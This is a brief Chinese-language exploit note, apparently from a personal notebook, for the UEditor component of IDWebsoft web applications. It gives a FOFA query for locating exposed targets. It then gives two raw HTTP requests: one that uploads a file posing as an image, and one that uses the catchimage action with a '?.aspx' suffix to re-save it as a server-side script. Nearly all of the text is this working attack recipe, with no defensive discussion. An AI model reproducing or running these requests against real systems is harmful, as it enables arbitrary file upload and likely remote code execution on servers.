# fofa 语句
```
web.body="idwebsoft"
```
# 文件上传
```
POST /IDWebsoft/JS/IDControls/UEditor/UEditorFillData.ashx?action=uploadimage HTTP/1.1

User-Agent: PostmanRuntime/7.42.0

Accept: */*

Host: host

Accept-Encoding: gzip, deflate

Connection: close

Content-Type: multipart/form-data; boundary=--------------------------224583795361117896791928

Content-Length: 1354

----------------------------224583795361117896791928

Content-Disposition: form-data; name="upfile"; filename="1.jpg"

Content-Type: image/png

1

----------------------------224583795361117896791928--
```
![[CleanShot2024-10-11at18.29.54@2x.png]]
![[CleanShot2024-10-11at18.31.05@2x.png]]
# 文件拉取
```
POST /IDWebSoft/JS/IDControls/UEditor/UEditorFillData.ashx?action=catchimage HTTP/1.1

Host: host

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0

Content-Type:application/x-www-form-urlencoded

Content-Length: 115

source[]=http://host/IDWebSoft/Accessary/2024/09/FTBUpload/Image/6386304920707012904760118.jpg?.aspx
```
![[CleanShot2024-10-11at18.31.33@2x.png]]
